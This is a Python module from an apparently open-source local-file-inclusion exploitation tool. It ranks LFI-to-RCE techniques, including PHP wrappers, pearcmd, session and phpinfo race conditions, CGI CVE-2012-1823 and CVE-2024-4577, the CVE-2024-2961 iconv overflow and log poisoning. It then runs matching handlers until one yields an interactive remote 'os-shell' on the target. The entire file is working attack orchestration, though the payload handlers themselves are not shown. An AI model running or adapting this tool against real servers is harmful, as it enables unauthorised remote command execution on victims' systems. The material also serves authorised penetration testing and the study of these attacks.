# BTteaLFI
# Copyright (C) 2024-2027 BTtea
#
# This file is licensed under GPLv2. See LICENSE.txt for details.

from lib.logger import ANSIColors
from lib.os_shell.base import BaseRceHandler
from lib.os_shell.handlers import (
    ExpectHandler, PhpInputHandler, CgiHandler, DataWrapperHandler)
from lib.os_shell.pearcmd_handler import PearcmdHandler
from lib.os_shell.session_handler import (
    SessionNoCleanupHandler, SessionRaceHandler)
from lib.os_shell.phpinfo_handler import PhpinfoRaceHandler
from lib.os_shell.filter_handler import PhpFilterHandler
from lib.os_shell.cve_2024_2961 import Cve2024_2961Handler
from lib.os_shell.log_poison_handler import (
    LogPoisonHandler, FILE_INCLUSION_TYPES)


# Technique types that MAY support RCE, in priority order.
# Higher priority = simpler / more reliable.
RCE_PRIORITY = [
    'expect:// wrapper',
    'php://input wrapper (code exec)',
    'CVE-2012-1823 (PHP CGI)',
    'CVE-2024-4577 (PHP CGI)',
    'data:// wrapper',
    'pearcmd (config-create)',
    'pearcmd (install)',
    'php://filter wrapper',
    'session upload progress (no cleanup)',
    'session upload progress race',
    'phpinfo race condition',
]


def run_os_shell(config, http_client, result):
    """Attempt RCE via all available techniques and start interactive os-shell."""
    findings = result.findings
    if not findings:
        return

    logger = config.logger
    logger.info("attempting to establish remote code execution for os-shell...")

    # Sort findings by RCE priority
    rce_findings = []
    for tech_type in RCE_PRIORITY:
        for f in findings:
            if f.technique_type == tech_type:
                rce_findings.append(f)

    if not rce_findings:
        # Check if we have file-inclusion findings for log poisoning
        file_incl = [
            f for f in findings
            if f.technique_type in FILE_INCLUSION_TYPES
            or f.technique_type.startswith('path truncation')]
        if not file_incl:
            logger.error("No RCE-exploitable LFI payload found.")
            return
        logger.info("no direct RCE techniques found, "
                    "attempting log poisoning for os-shell...")
        config._fingerprint_banner = getattr(result, 'app_banner', '')
        config._detected_os = getattr(result, 'os_type', '')
        if _try_log_poison(config, http_client, file_incl, logger):
            return
        logger.error("No RCE-exploitable LFI payload found.")
        return

    for finding in rce_findings:
        parts, inject_idx = _resolve_injection(config, finding)
        if parts is None:
            continue

        handler = _create_handler(config, http_client, finding, parts, inject_idx)
        if handler is None:
            continue

        logger.info(f"trying RCE via {finding.technique_type}...")

        if handler.setup():
            attempt = getattr(handler, '_won_attempt', None)
            suffix = f' (won on attempt {attempt})' if attempt else ''
            logger.info(
                f"os-shell established via {finding.technique_type}!{suffix}",
                bold=True)
            _interactive_loop(handler, logger)
            logger.info("cleaning up remote artifacts...")
            handler.cleanup()
            return

    # If php://filter was found but iconv chain RCE failed,
    # try CVE-2024-2961 (glibc iconv buffer overflow)
    php_filter_findings = [f for f in findings
                           if f.technique_type == 'php://filter wrapper']
    if php_filter_findings:
        logger.info(
            "php://filter detected as read-only, "
            "attempting CVE-2024-2961 (glibc iconv overflow)...")
        for f in php_filter_findings:
            parts, inject_idx = _resolve_injection(config, f)
            if parts is None:
                continue
            handler = Cve2024_2961Handler(
                config, http_client, f, parts, inject_idx)
            if handler.setup():
                logger.info(
                    "os-shell established via CVE-2024-2961!",
                    bold=True)
                _interactive_loop(handler, logger)
                logger.info("cleaning up remote artifacts...")
                handler.cleanup()
                return
        logger.warning("CVE-2024-2961 exploitation failed")

    # Log poisoning fallback for file-inclusion techniques (AP/RP/ST)
    file_inclusion_findings = [
        f for f in findings
        if f.technique_type in FILE_INCLUSION_TYPES
        or f.technique_type.startswith('path truncation')]
    if file_inclusion_findings:
        logger.info(
            "attempting log poisoning for os-shell...")
        config._fingerprint_banner = getattr(result, 'app_banner', '')
        config._detected_os = getattr(result, 'os_type', '')
        if _try_log_poison(config, http_client,
                           file_inclusion_findings, logger):
            return
        logger.warning("log poisoning failed")

    logger.error("No RCE-exploitable LFI payload found.")


# ======================================================================
# Helpers
# ======================================================================

def _try_log_poison(config, http_client, file_findings, logger):
    """Try log poisoning once using the first resolvable finding."""
    for f in file_findings:
        parts, inject_idx = _resolve_injection(config, f)
        if parts is None:
            continue
        handler = LogPoisonHandler(
            config, http_client, f, parts, inject_idx)
        if handler.setup():
            logger.info(
                "os-shell established via log poisoning!",
                bold=True)
            _interactive_loop(handler, logger)
            handler.cleanup()
            return True
        return False
    return False


def _resolve_injection(config, finding):
    """Resolve injection parts and index for a finding."""
    # CGI techniques don't use injection points
    if finding.technique_type in ('CVE-2012-1823 (PHP CGI)',
                                  'CVE-2024-4577 (PHP CGI)'):
        return [''], 0

    if finding.param_name.startswith('#') and finding.param_name.endswith('*'):
        parts, _ = config.target.get_injection_points(finding.http_method)
        inject_idx = int(finding.param_name[1:-1]) - 1
        return parts, inject_idx
    else:
        for pname, pparts, pidx in config.target.auto_inject_points(
                finding.http_method):
            if pname == finding.param_name:
                return pparts, pidx
        config.logger.warning(
            f"could not resolve injection point for "
            f"'{finding.param_name}'")
        return None, None


def _create_handler(config, http_client, finding, parts, inject_idx):
    """Create the appropriate RCE handler for a finding."""
    tech = finding.technique_type

    if tech == 'expect:// wrapper':
        return ExpectHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'php://input wrapper (code exec)':
        return PhpInputHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech in ('CVE-2012-1823 (PHP CGI)',
                  'CVE-2024-4577 (PHP CGI)'):
        return CgiHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'data:// wrapper':
        return DataWrapperHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech.startswith('pearcmd'):
        return PearcmdHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'session upload progress (no cleanup)':
        return SessionNoCleanupHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'session upload progress race':
        return SessionRaceHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'phpinfo race condition':
        return PhpinfoRaceHandler(
            config, http_client, finding, parts, inject_idx)
    elif tech == 'php://filter wrapper':
        return PhpFilterHandler(
            config, http_client, finding, parts, inject_idx)

    return None


def _interactive_loop(handler, logger):
    """Run the interactive os-shell> prompt loop."""
    logger.info("type 'q' or 'x' to quit")

    while True:
        try:
            cmd = input(f'{ANSIColors.BOLD}os-shell> {ANSIColors.RESET}')
        except (EOFError, KeyboardInterrupt):
            print()
            return

        cmd = cmd.strip()
        if not cmd:
            continue
        if cmd.lower() in ('q', 'x', 'exit', 'quit'):
            return

        output = handler.execute(cmd)
        if output is None:
            logger.warning(
                "command execution failed or returned no output")
        elif output == 'Q':
            return
        else:
            print(output)
